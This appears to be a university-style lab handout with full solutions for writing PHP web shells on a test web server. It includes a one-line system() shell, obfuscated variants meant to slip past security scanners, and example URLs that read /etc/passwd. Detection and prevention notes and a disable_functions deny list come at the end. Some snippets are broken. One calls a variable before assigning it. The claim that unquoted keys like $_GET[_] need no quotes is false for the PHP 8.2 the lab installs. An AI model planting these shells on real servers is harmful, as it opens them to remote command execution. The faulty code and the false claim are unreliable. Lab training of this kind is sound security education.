# PHP Shell Lab

Web shells are very common footholds for attackers and pen-testers alike. Getting write access to a web server that supports PHP is all it takes to try and get a PHP shell loaded.

---

## I. Lab Prep - Install PHP

On Rocky Web VM, to obtain a list of available PHP versions:
```bash
$ dnf module list php
```

Activate (enable) a newer module:
```bash
$ dnf module enable php:8.2
```

Install PHP with modules usually installed with it:
```bash
$ dnf install php php-cli php-gd php-curl php-zip php-mbstring
```

Validate installed version:
```bash
php -v
```

Create the file `/var/www/html/info.php` with the following syntax:
```php
<?php
    phpinfo();
?>
```

Restart httpd:
```bash
sudo systemctl restart httpd
```

On Kali, navigate to `http://your-web-server-ip/info.php` to display default PHP config info.

---

## Challenge 1 (80 Points): Build a simple PHP Shell that allows command execution through GET request

### Requirements

1. `/var/www/html` is the default web directory for Apache in CentOS

2. Create a PHP file that will use the "system" function for commands passed through GET parameters
   - This can be a simple 1-line script
   - `<?php` is the opening tag for php scripts. `?>` is the closing tag
   - `$_GET` is the built-in PHP variable for URL parameters passed through GET requests
     - Example: if url was `http://www.test.com/test.php?name=cyber`
     - Then `$_GET['name']` would be `cyber`
   - `system()` function - will run the system command within the parentheses

3. Use a browser to see if you can execute `cat /etc/passwd` through the php file
   - Remember - you can't send "spaces" through a URL, so need to use %encoding

4. Try other commands!

5. Submit screenshot(s) of browser showing command execution & successful php syntax

### Step-by-Step Solution

#### Step 1: Create the PHP Shell File

On your Rocky Web VM, create a new PHP file:
```bash
sudo nano /var/www/html/shell.php
```

#### Step 2: Write the Simple Shell Code

Add the following one-liner to the file:
```php
<?php system($_GET['cmd']); ?>
```

**How it works:**
- `$_GET['cmd']` retrieves the value of the `cmd` parameter from the URL
- `system()` executes whatever command is passed in the `cmd` parameter
- The output is automatically displayed in the browser

Save and exit (Ctrl+X, then Y, then Enter)

#### Step 3: Set Proper Permissions

Ensure Apache can read the file:
```bash
sudo chmod 644 /var/www/html/shell.php
sudo chown apache:apache /var/www/html/shell.php
```

#### Step 4: Test the Shell from Kali

Open a browser on Kali and navigate to:
```
http://your-rocky-ip/shell.php?cmd=whoami
```

You should see the output of the `whoami` command (likely "apache")

#### Step 5: Execute More Complex Commands

To execute `cat /etc/passwd`, you need to URL-encode the space:
```
http://your-rocky-ip/shell.php?cmd=cat%20/etc/passwd
```

**URL Encoding Reference:**
- Space = `%20`
- `/` = `%2F` (optional, forward slashes usually work)
- `|` = `%7C`
- `&` = `%26`
- `>` = `%3E`

#### Step 6: Try Additional Commands

Test various commands:
```
http://your-rocky-ip/shell.php?cmd=ls%20-la
http://your-rocky-ip/shell.php?cmd=pwd
http://your-rocky-ip/shell.php?cmd=cat%20/etc/hosts
http://your-rocky-ip/shell.php?cmd=uname%20-a
http://your-rocky-ip/shell.php?cmd=id
```

#### Step 7: Take Screenshots

Capture screenshots showing:
- The browser with the URL visible showing the command
- The output of multiple successful commands
- The source code of your `shell.php` file

---

## Challenge 2 (20 Points): Build a PHP Web Shell with minimal "letters"

Scanning tools may look for PHP files with common functions like `system()` and `exec()`. However, it is possible to use GET and POST parameters to send the PHP functions as well as the system commands.

### Requirements

1. Create a web shell that only has the method GET in the script

### Hints
- Collect both the PHP function (e.g. `system`) and the system command (e.g. `/etc/passwd`) as two different GET parameters
- Use `&` to join multiple GET parameters
  - Example: `http://www.test.com/test.php?firstname=cyber&lastname=duck`
- Underscores (and double underscores, triple underscores...) can be used in (or as) variable names
  - Example: `$_=foo` would be a variable called "_"

2. Submit screenshot(s) of browser showing command execution & successful php syntax

### Step-by-Step Solution

#### Understanding the Concept

The goal is to create a web shell that doesn't contain obvious strings like "system" or "exec" in the PHP file itself. Instead, we'll pass both the function name AND the command through GET parameters.

#### Step 1: Create the Minimal Shell File

On your Rocky Web VM:
```bash
sudo nano /var/www/html/minimal.php
```

#### Step 2: Write the Obfuscated Shell Code

Add this minimal code:
```php
<?php $_GET[_]($_GET[__]); ?>
```

**How it works:**
- `$_GET[_]` retrieves the first parameter (the function name, e.g., "system")
- `$_GET[__]` retrieves the second parameter (the command to execute)
- `$_GET[_]($_GET[__])` dynamically calls the function with the command as its argument
- Note: We use `_` and `__` as parameter names (no quotes needed for simple names)

Save and exit (Ctrl+X, then Y, then Enter)

#### Step 3: Set Proper Permissions

```bash
sudo chmod 644 /var/www/html/minimal.php
sudo chown apache:apache /var/www/html/minimal.php
```

#### Step 4: Test the Minimal Shell

From Kali, open a browser and navigate to:
```
http://your-rocky-ip/minimal.php?_=system&__=whoami
```

**Breaking down the URL:**
- `?_=system` - Sets the first parameter to the function name "system"
- `&__=whoami` - Sets the second parameter to the command "whoami"
- The PHP code executes: `system(whoami)`

#### Step 5: Execute More Commands

Try these examples:
```
http://your-rocky-ip/minimal.php?_=system&__=cat%20/etc/passwd
http://your-rocky-ip/minimal.php?_=system&__=ls%20-la
http://your-rocky-ip/minimal.php?_=passthru&__=id
http://your-rocky-ip/minimal.php?_=shell_exec&__=uname%20-a
```

**Note:** You can use different PHP execution functions:
- `system` - Executes and displays output
- `exec` - Executes and returns last line
- `passthru` - Executes and passes raw output
- `shell_exec` - Executes and returns full output

#### Step 6: Alternative Minimal Solutions

**Even more minimal (using just GET):**
```php
<?php $_GET[0]($_GET[1]); ?>
```
Usage: `http://your-rocky-ip/minimal.php?0=system&1=whoami`

**Using variable variables:**
```php
<?php $$_GET[a]($_GET[b]); ?>
```

**Single character variable:**
```php
<?php $_($ __); $_=$_GET[_]; $__=$_GET[__]; $_($__); ?>
```

#### Step 7: Why This Works

The key insight is that in PHP:
- Function names can be stored as strings in variables
- Variables can be called as functions: `$func = "system"; $func("ls");`
- This is called "variable functions" in PHP
- Security scanners looking for the literal string "system" won't find it

#### Step 8: Take Screenshots

Capture screenshots showing:
- The browser with the full URL visible including both parameters
- Successful execution of multiple commands
- The source code of your minimal shell showing the short PHP syntax
- Comparison showing how much smaller this code is vs Challenge 1

---

## Submission Requirements

### For Challenge 1 (80 Points):
- Screenshot(s) showing browser with URL visible executing commands like:
  - `whoami`
  - `cat /etc/passwd`
  - `ls -la`
  - At least 2-3 different commands
- Screenshot or text file showing the PHP source code of your shell
- Evidence of successful command execution and output

### For Challenge 2 (20 Points):
- Screenshot(s) showing browser with full URL visible including both parameters
- Demonstration of executing multiple commands using the minimal shell
- Screenshot or text file showing the minimal PHP source code
- Explanation of how the obfuscation technique works

### Best Practices for Screenshots:
- Ensure the URL bar is visible and readable
- Show the complete command output
- Include timestamps if possible
- Use multiple screenshots if one screen can't capture everything

---

## Troubleshooting

### Common Issues and Solutions

**Issue: "Permission denied" errors**
```bash
# Fix file permissions
sudo chmod 644 /var/www/html/shell.php
sudo chown apache:apache /var/www/html/shell.php

# Check SELinux context
sudo ls -Z /var/www/html/shell.php
sudo restorecon -v /var/www/html/shell.php
```

**Issue: Blank page or no output**
```bash
# Check Apache error logs
sudo tail -f /var/log/httpd/error_log

# Verify PHP is working
curl http://localhost/info.php

# Test PHP syntax
php -l /var/www/html/shell.php
```

**Issue: 404 Not Found**
- Verify the file exists: `ls -la /var/www/html/`
- Check Apache is running: `sudo systemctl status httpd`
- Verify firewall allows HTTP: `sudo firewall-cmd --list-all`

**Issue: Commands not executing in Challenge 2**
- Ensure parameter names match exactly (case-sensitive)
- Verify URL encoding for spaces and special characters
- Try using `passthru` instead of `system` for better output

---

## Security Notes

**WARNING:** These web shells are highly dangerous and should ONLY be used in controlled lab environments for educational purposes.

### Why Web Shells are Dangerous:
- Provide unauthorized remote code execution
- Can be used to escalate privileges
- Allow attackers to pivot to other systems
- Can exfiltrate sensitive data
- Difficult to detect when obfuscated

### Detection Methods:
- File integrity monitoring (AIDE, Tripwire)
- Web application firewalls (WAF) looking for suspicious patterns
- Regular code reviews and security audits
- Monitoring for unusual PHP functions in web directories
- Log analysis for suspicious HTTP requests

### Prevention:
- Validate and sanitize all user input
- Use proper file permissions (remove write access where not needed)
- Keep PHP and web server software updated
- Disable dangerous PHP functions: `disable_functions = exec,passthru,shell_exec,system`
- Implement Web Application Firewalls (ModSecurity)
- Regular security scanning and penetration testing

---

## Additional Learning Resources

### PHP Variable Functions:
- https://www.php.net/manual/en/functions.variable-functions.php

### URL Encoding Reference:
- Space: `%20`
- Exclamation: `%21`
- Double quote: `%22`
- Hash: `%23`
- Dollar: `%24`
- Ampersand: `%26`
- Single quote: `%27`
- Pipe: `%7C`
- Semicolon: `%3B`

### Useful PHP Execution Functions:
- `system()` - Execute command and display output
- `exec()` - Execute command and return last line
- `shell_exec()` - Execute command via shell and return output
- `passthru()` - Execute command and pass raw output to browser
- `popen()` - Opens process file pointer
- backticks (\`command\`) - Same as shell_exec()